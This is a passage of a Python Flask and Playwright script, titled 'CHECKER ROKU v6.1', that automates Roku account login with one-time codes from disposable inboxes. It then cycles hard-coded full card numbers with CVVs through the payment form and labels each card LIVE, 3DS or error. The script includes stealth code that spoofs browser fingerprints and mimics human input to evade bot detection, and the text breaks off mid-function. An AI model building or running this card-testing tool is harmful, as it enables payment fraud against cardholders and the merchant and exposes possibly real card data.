# server.py — v6.1 (flujo humano + Xvfb + sin sleeps innecesarios)
import os
import re
import time
import base64
import logging
import random
import threading
import subprocess
from datetime import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS
from playwright.sync_api import sync_playwright, TimeoutError as PlaywrightTimeout

import account_store
from mailtm_email import MailTMEmail

# ========== CONFIGURACIÓN ==========
HEADLESS = os.environ.get('HEADLESS', 'false').lower() == 'true'
ROKU_HOME_URL = 'https://my.roku.com/'
ROKU_ACCOUNT_URL = 'https://my.roku.com/account'
ROKU_PAYMENT_URL = 'https://my.roku.com/payment/account'

SYNC_TOKEN = os.environ.get('SYNC_TOKEN', '')

OTP_WAIT = int(os.environ.get('OTP_WAIT', '120'))
MAX_RETRIES_PER_CARD = int(os.environ.get('MAX_RETRIES_PER_CARD', '2'))
MAX_ACCOUNT_RETRIES = int(os.environ.get('MAX_ACCOUNT_RETRIES', '3'))

# 🔥 Si Roku no redirige en este tiempo post-OTP → abortamos (NO forzar goto)
POST_OTP_REDIRECT_WAIT = int(os.environ.get('POST_OTP_REDIRECT_WAIT', '45'))

BILLING_ADDRESS = "Av. Reforma 123"
BILLING_CITY = "Ciudad de México"
BILLING_REGION = "CDMX"
BILLING_POSTAL = "06000"
FIXED_CVV = "0000"

CARD_INPUTS = [
    "5256784430016294|03|2030|538",
    "5256784430057793|03|2030|712",
    "5256784430073196|03|2030|465",
    "5256784430030097|03|2030|245",
    "5256784430038298|03|2030|445",
    "5256784430072495|03|2030|539",
    "5256784430021690|03|2030|237",
    "5256784430017490|03|2030|678",
    "5256784430038991|03|2030|952",
    "5256784430012590|03|2030|261",
    "5256784430089390|03|2030|425",
    "5256784430096494|03|2030|953",
    "5256784430097591|03|2030|348",
    "5256784430019595|03|2030|237",
    "5256784430003995|03|2030|258",
]

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

app = Flask(__name__)
CORS(app)

checking_status = {
    'active': False, 'processed': 0, 'success': 0, 'error': 0,
    'current': '', 'results': [], 'thread': None
}

_check_lock = threading.Lock()


# =====================================================================
# CHECKER ROKU v6.1
# =====================================================================
class RokuPaymentChecker:
    PAUSE = 2.5
    PAYMENT_PAUSE = 3.0
    SELECT_TIMEOUT = 2000

    def __init__(self, headless=True):
        self.headless = headless

    # ---------- Stealth ----------
    def _stealth_js(self):
        return """
            Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
            Object.defineProperty(navigator, 'languages', { get: () => ['es-MX', 'es', 'en-US', 'en'] });
            Object.defineProperty(navigator, 'plugins', {
                get: () => [
                    { name: 'PDF Viewer', filename: 'internal-pdf-viewer', description: 'Portable Document Format' },
                    { name: 'Chrome PDF Viewer', filename: 'internal-pdf-viewer', description: 'Portable Document Format' },
                    { name: 'Chromium PDF Viewer', filename: 'internal-pdf-viewer', description: 'Portable Document Format' }
                ]
            });
            if (!window.chrome) { window.chrome = { runtime: {}, loadTimes: function() {}, csi: function() {}, app: {} }; }
            else {
                window.chrome.runtime = window.chrome.runtime || {};
                window.chrome.app = window.chrome.app || {};
                window.chrome.loadTimes = window.chrome.loadTimes || function() {};
                window.chrome.csi = window.chrome.csi || function() {};
            }
            if (navigator.permissions && navigator.permissions.query) {
                const originalQuery = navigator.permissions.query.bind(navigator.permissions);
                navigator.permissions.query = (parameters) => (
                    parameters.name === 'notifications' ? Promise.resolve({ state: Notification.permission }) : originalQuery(parameters)
                );
            }
            Object.defineProperty(navigator, 'hardwareConcurrency', { get: () => 8 });
            Object.defineProperty(navigator, 'deviceMemory', { get: () => 8 });
            Object.defineProperty(navigator, 'platform', { get: () => 'Win32' });
            Object.defineProperty(navigator, 'vendor', { get: () => 'Google Inc.' });
            const getParameter = WebGLRenderingContext.prototype.getParameter;
            WebGLRenderingContext.prototype.getParameter = function(parameter) {
                if (parameter === 37445) return 'Intel Inc.';
                if (parameter === 37446) return 'Intel Iris OpenGL Engine';
                return getParameter.call(this, parameter);
            };
            const originalToDataURL = HTMLCanvasElement.prototype.toDataURL;
            HTMLCanvasElement.prototype.toDataURL = function() {
                const ctx = this.getContext('2d');
                if (ctx) {
                    try {
                        const imageData = ctx.getImageData(0, 0, this.width, this.height);
                        for (let i = 0; i < imageData.data.length; i += 1000) imageData.data[i] = imageData.data[i] ^ 1;
                        ctx.putImageData(imageData, 0, 0);
                    } catch (e) {}
                }
                return originalToDataURL.apply(this, arguments);
            };
            try {
                const origGetChannelData = AudioBuffer.prototype.getChannelData;
                AudioBuffer.prototype.getChannelData = function() {
                    const data = origGetChannelData.apply(this, arguments);
                    for (let i = 0; i < data.length; i += 100) data[i] += 0.0000001;
                    return data;
                };
            } catch (e) {}
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Array;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Promise;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Symbol;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Window;
            if (window.Notification) {
                Object.defineProperty(Notification, 'permission', { get: () => 'default' });
            }
        """

    def _random_user_agent(self):
        return random.choice([
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        ])

    def _random_viewport(self):
        return random.choice([
            {'width': 1366, 'height': 768},
            {'width': 1920, 'height': 1080},
            {'width': 1536, 'height': 864},
            {'width': 1440, 'height': 900},
            {'width': 1600, 'height': 900},
        ])

    def _launch_browser(self, playwright):
        logger.info(f"🌐 Lanzando Chromium (headless={self.headless})...")
        browser = playwright.chromium.launch(
            headless=self.headless,
            slow_mo=150,
            args=[
                '--no-sandbox',
                '--disable-setuid-sandbox',
                '--disable-blink-features=AutomationControlled',
                '--disable-features=IsolateOrigins,site-per-process',
                '--disable-dev-shm-usage',
                '--no-first-run',
                '--no-default-browser-check',
                '--disable-infobars',
                '--window-size=1366,768',
            ]
        )
        logger.info("🌐 Chromium lanzado ✅")
        return browser

    def _cleanup(self, page, context, browser, playwright):
        try:
            if page:
                page.close()
        except Exception:
            pass
        try:
            if context:
                context.close()
        except Exception:
            pass
        try:
            if browser:
                browser.close()
        except Exception:
            pass
        try:
            if playwright:
                playwright.stop()
        except Exception:
            pass

    # ---------- Interacción humana ----------
    def _human_delay(self, min_s=0.8, max_s=2.5):
        time.sleep(random.uniform(min_s, max_s))

    def _bezier_move(self, page, start, end, steps=25):
        try:
            sx, sy = start
            ex, ey = end
            cx = sx + (ex - sx) * 0.5 + random.randint(-100, 100)
            cy = sy + (ey - sy) * 0.5 + random.randint(-100, 100)
            for i in range(1, steps + 1):
                t = i / steps
                x = (1 - t) ** 2 * sx + 2 * (1 - t) * t * cx + t ** 2 * ex
                y = (1 - t) ** 2 * sy + 2 * (1 - t) * t * cy + t ** 2 * ey
                page.mouse.move(x, y)
                time.sleep(random.uniform(0.005, 0.02))
        except Exception:
            pass

    def _human_move_to(self, page, x, y):
        try:
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            current = (
                random.randint(100, vp['width'] - 100),
                random.randint(100, vp['height'] - 100),
            )
            self._bezier_move(page, current, (x, y))
        except Exception:
            try:
                page.mouse.move(x, y)
            except Exception:
                pass

    def _warmup(self, page, seconds=6):
        logger.info(f"🔥 Warm-up: {seconds}s...")
        start = time.time()
        vp = page.viewport_size or {'width': 1366, 'height': 768}
        while time.time() - start < seconds:
            try:
                tx = random.randint(150, vp['width'] - 150)
                ty = random.randint(150, vp['height'] - 150)
                self._human_move_to(page, tx, ty)
                self._human_delay(0.4, 1.0)
                if random.random() < 0.4:
                    page.mouse.wheel(0, random.randint(80, 400))
                    self._human_delay(0.3, 0.8)
                self._human_delay(0.5, 1.5)
            except Exception:
                break

    def _jiggle(self, page):
        try:
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            self._human_move_to(
                page,
                random.randint(100, vp['width'] - 100),
                random.randint(100, vp['height'] - 100),
            )
            self._human_delay(0.3, 0.8)
        except Exception:
            pass

    def _human_type(self, page, locator, value, field_name):
        try:
            locator.scroll_into_view_if_needed(timeout=3000)
            box = locator.bounding_box()
            if box:
                tx = box['x'] + box['width'] * random.uniform(0.4, 0.6)
                ty = box['y'] + box['height'] * random.uniform(0.4, 0.6)
                self._human_move_to(page, tx, ty)
                self._human_delay(0.2, 0.5)
            locator.click()
            self._human_delay(0.3, 0.7)
            locator.fill("")
            self._human_delay(0.2, 0.4)
            for char in value:
                locator.type(char, delay=0)
                if random.random() < 0.15:
                    time.sleep(random.uniform(0.15, 0.4))
                else:
                    time.sleep(random.uniform(0.05, 0.15))
            self._human_delay(0.3, 0.6)
            if locator.input_value() == value:
                logger.info(f"   ✅ {field_name} = '{value}'")
                return True
            return False
        except Exception as e:
            logger.debug(f"human_type {field_name}: {e}")
            return False

    def _try_fill(self, page, candidates, value, field_name):
        for sel in candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0:
                    continue
                if not loc.is_visible() or not loc.is_editable():
                    continue
                if self._human_type(page, loc, value, field_name):
                    return True
            except Exception:
                pass
        logger.error(f"   ❌ NO se pudo rellenar {field_name}")
        return False

    # ---------- Relleno de campos de pago ----------
    def _fill_mui_input(self, page, selector_candidates, value, field_name):
        value_digits = re.sub(r'\D', '', value)
        is_numeric = len(value_digits) >= 6
        for sel in selector_candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                box = loc.bounding_box()
                if box:
                    self._human_move_to(
                        page,
                        box['x'] + box['width'] * 0.5,
                        box['y'] + box['height'] * 0.5,
                    )
                    self._human_delay(0.2, 0.5)
                loc.click()
                self._human_delay(0.2, 0.4)
                loc.fill("", timeout=3000)
                self._human_delay(0.1, 0.3)
                for char in value:
                    loc.type(char, delay=0)
                    time.sleep(random.uniform(0.04, 0.12))
                self._human_delay(0.4, 0.8)
                current = loc.input_value()
                current_digits = re.sub(r'\D', '', current)
                match = (current_digits == value_digits) if is_numeric else (current == value)
                if match:
                    logger.info(f"      ✅ {field_name} = '{current}'")
                    return True
            except Exception:
                pass
        return False

    def _replace_card_number(self, page, card_number):
        expected_digits = re.sub(r'\D', '', card_number)
        for sel in [
            'input#roku-pay-card-form-number',
            'input[data-cy="roku-pay-card-form-number-input"]',
            'input[name="cc_number"]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                box = loc.bounding_box()
                if box:
                    self._human_move_to(
                        page,
                        box['x'] + box['width'] / 2,
                        box['y'] + box['height'] / 2,
                    )
                    self._human_delay(0.2, 0.4)
                loc.dblclick()
                self._human_delay(0.3, 0.6)
                page.keyboard.press("Backspace")
                self._human_delay(0.2, 0.4)
                if loc.input_value():
                    loc.fill("")
                    self._human_delay(0.1, 0.3)
                for char in card_number:
                    loc.type(char, delay=0)
                    time.sleep(random.uniform(0.05, 0.15))
                self._human_delay(0.4, 0.8)
                if re.sub(r'\D', '', loc.input_value()) == expected_digits:
                    logger.info(f"      ✅ Número reemplazado = '{loc.input_value()}'")
                    return True
            except Exception:
                pass
        return False

    def _fill_card_number_smart(self, page, card_number):
        for sel in [
            'input#roku-pay-card-form-number',
            'input[data-cy="roku-pay-card-form-number-input"]',
            'input[name="cc_number"]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                current = loc.input_value() or ""
                if len(re.sub(r'\D', '', current)) >= 13:
                    return self._replace_card_number(page, card_number)
                return self._fill_mui_input(page, [sel], card_number, "Número tarjeta")
            except Exception:
                continue
        return False

    def _ensure_address_filled(self, page):
        """Dirección, ciudad, región, CP. Sin teléfono."""
        logger.info("   📝 Verificando dirección...")
        fields = [
            (['input#roku-pay-billing-address-line1'], BILLING_ADDRESS, "Dirección"),
            (['input#roku-pay-billing-address-city'], BILLING_CITY, "Ciudad"),
            (['input#roku-pay-billing-address-state'], BILLING_REGION, "Región"),
            (['input#roku-pay-billing-address-postalCode'], BILLING_POSTAL, "Código Postal"),
        ]
        for selectors, value, name in fields:
            filled = False
            for sel in selectors:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0 and loc.is_visible() and loc.input_value().strip():
                        filled = True
                        break
                except Exception:
                    pass
            if not filled:
                self._fill_mui_input(page, selectors, value, name)
                self._human_delay(0.4, 0.8)

    def _close_modal_x(self, page):
        try:
            btn = page.locator('button:has(svg path[d*="M4.565 4.146"])').first
            if btn.count() > 0 and btn.is_visible():
                btn.click()
                self._human_delay(1.5, 2.5)
                return True
        except Exception:
            pass
        try:
            page.keyboard.press("Escape")
            self._human_delay(1.0, 2.0)
            return True
        except Exception:
            pass
        return False

    def _modal_is_open(self, page):
        try:
            return page.locator('input#roku-pay-card-form-number').first.is_visible()
        except Exception:
            return False

    def _open_card_panel_normal(self, page):
        try:
            option = page.locator('p:has-text("Tarjeta de crédito o débito")').first
            if option.count() > 0 and option.is_visible():
                box = option.bounding_box()
                if box:
                    self._human_move_to(
                        page,
                        box['x'] + box['width'] / 2,
                        box['y'] + box['height'] / 2,
                    )
                    self._human_delay(0.3, 0.7)
                option.click()
                logger.info("   ✅ Panel abierto")
                self._human_delay(1.5, 2.5)
                return True
        except Exception:
            pass
        try:
            self._human_delay(0.5, 1.0)
            page.locator('text=Tarjeta de crédito').first.click(timeout=3000)
            logger.info("   ✅ Panel abierto (fallback)")
            self._human_delay(1.5, 2.5)
            return True
        except Exception:
            pass
        return False

    def _click_replace_payment_method(self, page):
        self._human_delay(1.5, 2.5)
        replace_clicked = False
        try:
            link = page.locator('[data-cy="roku-pay-mop-card-replace-link"]').first
            if link.count() > 0 and link.is_visible():
                link.click()
                replace_clicked = True
        except Exception:
            pass
        if not replace_clicked:
            try:
                link = page.get_by_text('Reemplazar el método de pago').first
                if link.count() > 0 and link.is_visible():
                    link.click()
                    replace_clicked = True
            except Exception:
                pass
        if not replace_clicked:
            return self._open_card_panel_normal(page)
        self._human_delay(2.0, 3.0)
        return self._open_card_panel_normal(page)

    # ==================================================================
    # FLUJO HUMANO: navegación a payment/account
    # ==================================================================
    def _navigate_to_payment_page(self, page):
        """
        Navega a /payment/account simulando flujo humano:
          1. Si ya estamos → OK
          2. Hover ícono usuario → clic "Mi cuenta"
          3. En /account → clic "Actualizar métodos de pago"
          4. Fallback goto /account (NO /payment directo)
        """
        logger.info("🧭 Navegando a payment/account como humano...")
        cur = (page.url or "").lower()

        if 'payment/account' in cur:
            logger.info(f"   ✅ Ya en payment/account → {page.url}")
            return True

        if 'signin' in cur or 'login' in cur:
            logger.error(f"   ❌ En /signin, no podemos navegar: {page.url}")
            try:
                page.screenshot(path='/tmp/payment_failed.png', full_page=True)
                with open('/tmp/payment_failed.html', 'w', encoding='utf-8') as f:
                    f.write(page.content())
                logger.info("   💾 Guardado /tmp/payment_failed.{png,html}")
            except Exception:
                pass
            return False

        # Si no estamos en /account → buscar menú
        if 'my.roku.com/account' not in cur:
            logger.info(f"   📍 No en /account (actual: {page.url}), buscando menú...")

            # Ir a home si no estamos en my.roku.com
            if 'my.roku.com' not in cur:
                try:
                    page.goto(ROKU_HOME_URL, wait_until='domcontentloaded', timeout=30000)
                    self._human_settle(page, seconds=2)
                except PlaywrightTimeout:
                    pass

            clicked_account = False
            try:
                user_icon = page.locator(
                    'img.desktop-nav-signin-logo, img[alt*="cuenta" i], '
                    'button[aria-label*="cuenta" i], [data-testid*="account" i]'
                ).first
                if user_icon.count() > 0 and user_icon.is_visible():
                    box = user_icon.bounding_box()
                    if box:
                        self._human_move_to(
                            page,
                            box['x'] + box['width'] / 2,
                            box['y'] + box['height'] / 2,
                        )
                        self._human_delay(0.5, 1.0)
                        page.mouse.move(
                            box['x'] + box['width'] / 2,
                            box['y'] + box['height'] / 2 + 15,
                        )
                        self._human_delay(0.4, 0.8)
                    logger.info("   ✅ Hover sobre ícono de usuario")

                account_link = page.get_by_role("menuitem", name="Mi cuenta").first
                if account_link.count() == 0:
                    account_link = page.get_by_role("link", name=re.compile(
                        r"mi cuenta|my account", re.IGNORECASE
                    )).first
                if account_link.count() == 0:
                    account_link = page.locator('a.nav-link[href*="/account"]').first

                if account_link.count() > 0 and account_link.is_visible():
                    box = account_link.bounding_box()
                    if box:
                        self._human_move_to(
                            page,
                            box['x'] + box['width'] / 2,
                            box['y'] + box['height'] / 2,
                        )
                        self._human_delay(0.3, 0.6)
                    account_link.click()
                    logger.info("   ✅ Clic en 'Mi cuenta'")
                    self._human_delay(1.5, 2.5)
                    clicked_account = True
            except Exception as e:
                logger.warning(f"   ⚠️ Error clic 'Mi cuenta': {e}")

            if not clicked_account or 'my.roku.com/account' not in page.url.lower():
                logger.info(f"   ℹ️ Fallback: goto {ROKU_ACCOUNT_URL}")
                try:
                    page.goto(ROKU_ACCOUNT_URL,
                              wait_until='domcontentloaded', timeout=30000)
                    self._human_delay(1.5, 2.5)
                except PlaywrightTimeout:
                    pass

        if 'signin' in page.url.lower() or 'login' in page.url.lower():
            logger.error(f"   ❌ Redirigió a login al ir a /account: {page.url}")
            try:
                page.screenshot(path='/tmp/payment_failed.png', full_page=True)
            except Exception:
                pass
            return False

        logger.info(f"   📍 En /account ({page.url}), buscando 'Actualizar métodos de pago'...")

        try:
            page.mouse.wheel(0, 400)
            self._human_delay(0.5, 1.0)
        except Exception:
            pass

        clicked_payment = False
        try:
            payment_btn = page.locator(
                'p[data-cy="payment-title"], '
                'a[href*="/payment"], '
                'button:has-text("Actualizar métodos de pago")'
            ).first
            if payment_btn.count() == 0:
                payment_btn = page.get_by_text(re.compile(
                    r"actualizar m[ée]todos de pago|update payment", re.IGNORECASE
                )).first

            if payment_btn.count() > 0 and payment_btn.is_visible():
                box = payment_btn.bounding_box()
                if box:
                    self._human_move_to(
                        page,
                        box['x'] + box['width'] / 2,
                        box['y'] + box['height'] / 2,
                    )
                    self._human_delay(0.3, 0.7)
                payment_btn.click()
                logger.info("   ✅ Clic en 'Actualizar métodos de pago'")
                self._human_delay(2.0, 3.0)
                clicked_payment = True
        except Exception as e:
            logger.warning(f"   ⚠️ Error clic payment button: {e}")

        final_url = (page.url or "").lower()
        if 'payment/account' in final_url:
            logger.info(f"   ✅ Llegamos a payment/account → {page.url}")
            return True

        # Fallback: goto directo a payment (última opción)
        if not clicked_payment or 'payment/account' not in final_url:
            logger.warning(f"   ⚠️ Clic payment no llegó, fallback goto directo")
            try:
                page.goto(ROKU_PAYMENT_URL,
                          wait_until='domcontentloaded', timeout=30000)
                self._human_delay(1.5, 2.5)
            except PlaywrightTimeout:
                pass

        if 'payment/account' in page.url.lower():
            logger.info(f"   ✅ Fallback OK → {page.url}")
            return True
        if 'signin' in page.url.lower() or 'login' in page.url.lower():
            logger.error(f"   ❌ Fallback también redirigió a login: {page.url}")
            try:
                page.screenshot(path='/tmp/payment_failed.png', full_page=True)
                with open('/tmp/payment_failed.html', 'w', encoding='utf-8') as f:
                    f.write(page.content())
            except Exception:
                pass
            return False

        logger.error(f"   ❌ No pudimos llegar a payment. URL: {page.url}")
        return False

    # ==================================================================
    # DETECCIÓN RESULTADO
    # ==================================================================
    def _visible_text(self, page, pattern):
        try:
            loc = page.get_by_text(re.compile(pattern, re.IGNORECASE))
            for i in range(loc.count()):
                try:
                    if loc.nth(i).is_visible(timeout=100):
                        return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _has_success_signal(self, page, card_last4):
        for pat in [
            r'se guard[óo] tu m[ée]todo de pago',
            r'se guardo tu metodo de pago',
            r'm[ée]todo de pago guardado',
            r'payment method (?:was )?saved',
        ]:
            if self._visible_text(page, pat):
                return True
        try:
            loc = page.locator(
                f"text=/[•●○▪▫◾◽*]{{2,}}\\s*{re.escape(card_last4)}/"
            )
            for i in range(loc.count()):
                try:
                    if loc.nth(i).is_visible(timeout=100):
                        return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _has_error_signal_visible(self, page):
        for pat in [
            r'se produjo un error',
            r'no se puede validar',
            r'comprueba los datos',
            r'error al guardar',
            r'tarjeta (?:inv[áa]lida|rechazada)',
        ]:
            if self._visible_text(page, pat):
                return True
        try:
            alerts = page.locator('[role="alert"]')
            for i in range(alerts.count()):
                try:
                    if alerts.nth(i).is_visible(timeout=100):
                        txt = (alerts.nth(i).inner_text(timeout=200) or "").lower()
                        if ('error' in txt or 'no se pudo' in txt
                                or 'rechaz' in txt):
                            return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _detect_3ds(self, page):
        try:
            if len(page.context.pages) > 1:
                return True
        except Exception:
            pass
        try:
            for frame in page.frames:
                fu = (frame.url or "").lower()
                if any(k in fu for k in
                       ['challenge', '3dsecure', 'cardinal', 'centinel', 'acs.']):
                    return True
        except Exception:
            pass
        for pat in [
            r'3d secure', r'authentication required',
            r'verify your identity', r'verificaci[oó]n de seguridad',
            r'challenge required', r'autenticaci[oó]n de tarjeta',
        ]:
            if self._visible_text(page, pat):
                return True
        return False

    def _detect_payment_result(self, page, card_last4, timeout=20):
        logger.info(f"   ⏳ Esperando resultado para ****{card_last4}...")
        self._human_delay(3.0, 4.5)

        for _ in range(6):
            if not self._has_error_signal_visible(page):
                break
            time.sleep(1)

        start = time.time()
        while time.time() - start < timeout:
            if self._detect_3ds(page):
                logger.info("   ⚠️ 3DS detectado")
                return '3DS'
            if self._has_success_signal(page, card_last4):
                logger.info("   ✅ Éxito visible → LIVE")
                return 'LIVE'
            if self._has_error_signal_visible(page):
                logger.warning("   ⚠️ Error visible → ERROR_TEMP")
                try:
                    with open('/tmp/last_check.html', 'w', encoding='utf-8') as f:
                        f.write(page.content())
                except Exception:
                    pass
                return 'ERROR_TEMP'
            time.sleep(0.8)

        logger.warning(f"   ⚠️ Sin señal en {timeout}s → UNKNOWN")
        return 'UNKNOWN'

    def _click_save_button(self, page):
        self._jiggle(page)
        self._human_delay(0.3, 0.8)
        for btn_sel in ['button[data-cy*="submit" i]',
                        'button[data-cy*="save" i]',
                        'button[type="submit"]']:
            try:
                btn = page.locator(btn_sel).first
                if btn.count() > 0 and btn.is_visible():
                    box = btn.bounding_box()
                    if box:
                        self._human_move_to(
                            page,
                            box['x'] + box['width'] / 2,
                            box['y'] + box['height'] / 2,
                        )
                        self._human_delay(0.2, 0.5)
                    btn.click()
                    return True
            except Exception:
                continue
        for btn_text in ['Guardar', 'Continuar', 'Save', 'Agregar']:
            try:
                btn = page.get_by_role("button", name=re.compile(btn_text, re.IGNORECASE))
                if btn.count() > 0 and btn.first.is_visible():
                    btn.first.click()
                    return True
            except Exception:
                continue
        return False

    def _human_settle(self, page, seconds=5):
        logger.info(f"⏸️ Settle {seconds}s...")
        start = time.time()
        vp = page.viewport_size or {'width': 1366, 'height': 768}
        while time.time() - start < seconds:
            try:
                tx = random.randint(150, vp['width'] - 150)
                ty = random.randint(150, vp['height'] - 150)
                self._human_move_to(page, tx, ty)
                self._human_delay(0.5, 1.0)
                if random.random() < 0.4:
                    page.mouse.wheel(0, random.randint(100, 300))
                    self._human_delay(0.3, 0.7)
            except Exception:
                break

    # ==================================================================
    # LOGIN + OTP
    # ==================================================================
    def _detect_otp_prompt(self, page):
        for kw in [
            'verification code', 'código de verificación', 'codigo de verificacion',
            'enter the code', 'enter code', 'code we sent', 'código enviado',
            'one-time', 'two-factor', '2-step', 'verifica tu identidad',
            "verify it's you", 'verify its you', 'ingresa el código',
        ]:
            try:
                loc = page.get_by_text(re.compile(kw, re.IGNORECASE))
                if loc.count() > 0 and loc.first.is_visible(timeout=200):
                    return True
            except Exception:
                pass
        for sel in [
            'input[autocomplete="one-time-code"]',
            'input[name*="code" i]',
            'input[id*="code" i]',
            'input[name="otp"]',
            'input[id="otp"]',
            'input[inputmode="numeric"]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    return True
            except Exception:
                pass
        return False

    def _fill_otp(self, page, otp):
        for sel in [
            'input[autocomplete="one-time-code"]',
            'input[name*="code" i]',
            'input[id*="code" i]',
            'input[name="otp"]',
            'input[id="otp"]',
            'input[inputmode="numeric"]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    loc.click()
                    self._human_delay(0.2, 0.4)
                    loc.fill("")  # 🔥 LIMPIAR primero
                    self._human_delay(0.1, 0.3)
                    loc.fill(otp)
                    self._human_delay(0.3, 0.6)
                    logger.info("   ✅ OTP rellenado")
                    for txt in ['Verify', 'Verificar', 'Continue', 'Continuar',
                                'Submit', 'Enviar', 'Next', 'Siguiente']:
                        try:
                            btn = page.get_by_role(
                                "button", name=re.compile(txt, re.IGNORECASE)
                            )
                            if btn.count() > 0 and btn.first.is_visible():
                                btn.first.click()
                                logger.info(f"   ✅ Clic '{txt}' (OTP)")
                                return True
                        except Exception:
                            continue
                    try:
                        page.keyboard.press("Enter")
                        return True
                    except Exception:
                        pass
            except Exception:
                continue
        return False
    def _detect_otp_error(self, page):
        """Detecta si Roku rechazó el OTP: 'código incorrecto', 'invalid code', etc."""
        error_patterns = [
            r'c[oó]digo que ingresaste es incorrecto',
            r'c[oó]digo es incorrecto',
            r'c[oó]digo incorrecto',
            r'comprueba el c[oó]digo',
            r'c[oó]digo inv[áa]lido',
            r'c[oó]digo no v[áa]lido',
            r'verifica el c[oó]digo',
            r'code you entered is incorrect',
            r'invalid code',
            r'incorrect code',
            r'verification code is invalid',
            r'wrong code',
        ]
        for pat in error_patterns:
            if self._visible_text(page, pat):
                logger.warning(f"   ⚠️ Error OTP detectado: '{pat}'")
                return True
        return False

    def _click_resend_code(self, page):
        """Intenta clicar 'Reenviar código' si está disponible."""
        resend_patterns = [
            'Reenviar código', 'Reenviar el código', 'Enviar de nuevo',
            'Resend code', 'Resend', 'Send again', 'Reenviar',
        ]

        # 1) Buscar botón/link por texto
        for txt in resend_patterns:
            try:
                btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE)).first
                if btn.count() > 0 and btn.is_visible():
                    box = btn.bounding_box()
                    if box:
                        self._human_move_to(
                            page,
                            box['x'] + box['width'] / 2,
                            box['y'] + box['height'] / 2,
                        )
                        self._human_delay(0.2, 0.5)
                    btn.click()
                    logger.info(f"   📨 Clic '{txt}' (reenviar)")
                    self._human_delay(1.5, 2.5)
                    return True
            except Exception:
                pass

        # 2) Buscar link
        for txt in resend_patterns:
            try:
                link = page.get_by_role("link", name=re.compile(txt, re.IGNORECASE)).first
                if link.count() > 0 and link.is_visible():
                    link.click()
                    logger.info(f"   📨 Clic link '{txt}' (reenviar)")
                    self._human_delay(1.5, 2.5)
                    return True
            except Exception:
                pass

        # 3) Buscar texto genérico
        for txt in resend_patterns:
            try:
                loc = page.get_by_text(re.compile(txt, re.IGNORECASE)).first
                if loc.count() > 0 and loc.is_visible():
                    loc.click()
                    logger.info(f"   📨 Clic texto '{txt}' (reenviar)")
                    self._human_delay(1.5, 2.5)
                    return True
            except Exception:
                pass

        logger.warning("   ⚠️ No se encontró botón de reenviar código")
        return False

    def _wait_login_outcome(self, page, email_client: MailTMEmail, timeout=150,
                            initial_ignore_ids=None):
        """
        🔥 v6.2:
        - ignora OTPs viejos (initial_ignore_ids)
        - detecta "código incorrecto"
        - si falla, marca como leído, reenvía, espera uno nuevo, reintenta
        - NO fuerza goto post-OTP
        """
        start = time.time()
        otp_attempted = False
        otp_completed_at = None
        ignored_ids = set(initial_ignore_ids or [])
        otp_retry_count = 0
        MAX_OTP_RETRIES = 2

        while time.time() - start < timeout:
            try:
                cur = page.url.lower()
                if 'signin' not in cur and 'login' not in cur and 'otp' not in cur:
                    if 'my.roku.com' in cur:
                        logger.info(f"   ✅ Login OK → {page.url}")
                        return True
            except Exception:
                pass

            # --- Primer intento de OTP ---
            if not otp_attempted and self._detect_otp_prompt(page):
                logger.info("🔐 OTP detectado → esperando email NUEVO...")
                otp_attempted = True

                otp, _ = email_client.wait_for_otp(
                    timeout=OTP_WAIT, ignore_ids=ignored_ids
                )
                if not otp:
                    logger.error("   ❌ OTP no llegó")
                    return False

                if not self._fill_otp(page, otp):
                    logger.error("   ❌ No se pudo rellenar OTP")
                    return False

                otp_completed_at = time.time()
                logger.info(
                    f"   ⏳ OTP enviado. Esperando resultado "
                    f"(redirect máx {POST_OTP_REDIRECT_WAIT}s)..."
                )
                continue

            # --- Detectar "código incorrecto" ---
            if otp_completed_at and self._detect_otp_error(page):
                logger.warning(
                    f"   ⚠️ OTP RECHAZADO por Roku (intento {otp_retry_count + 1}/{MAX_OTP_RETRIES + 1})"
                )
                if otp_retry_count >= MAX_OTP_RETRIES:
                    logger.error("   ❌ Máximo de reintentos de OTP alcanzado")
                    try:
                        page.screenshot(path='/tmp/otp_error.png', full_page=True)
                    except Exception:
                        pass
                    return False

                # Marcar TODOS como leídos (incluye el que acabamos de fallar)
                logger.info("   📧 Marcando emails actuales como leídos...")
                new_ignored = email_client.mark_all_seen()
                ignored_ids.update(new_ignored)

                # Intentar reenviar código
                logger.info("   📨 Intentando reenviar código...")
                resent = self._click_resend_code(page)
                if not resent:
                    logger.warning("   ⚠️ No se pudo reenviar, esperando nuevo email de todos modos...")

                # Esperar nuevo OTP (excluyendo todos los viejos)
                logger.info(
                    f"   📬 Esperando OTP NUEVO (ignorando {len(ignored_ids)} msgs)..."
                )
                otp, _ = email_client.wait_for_otp(
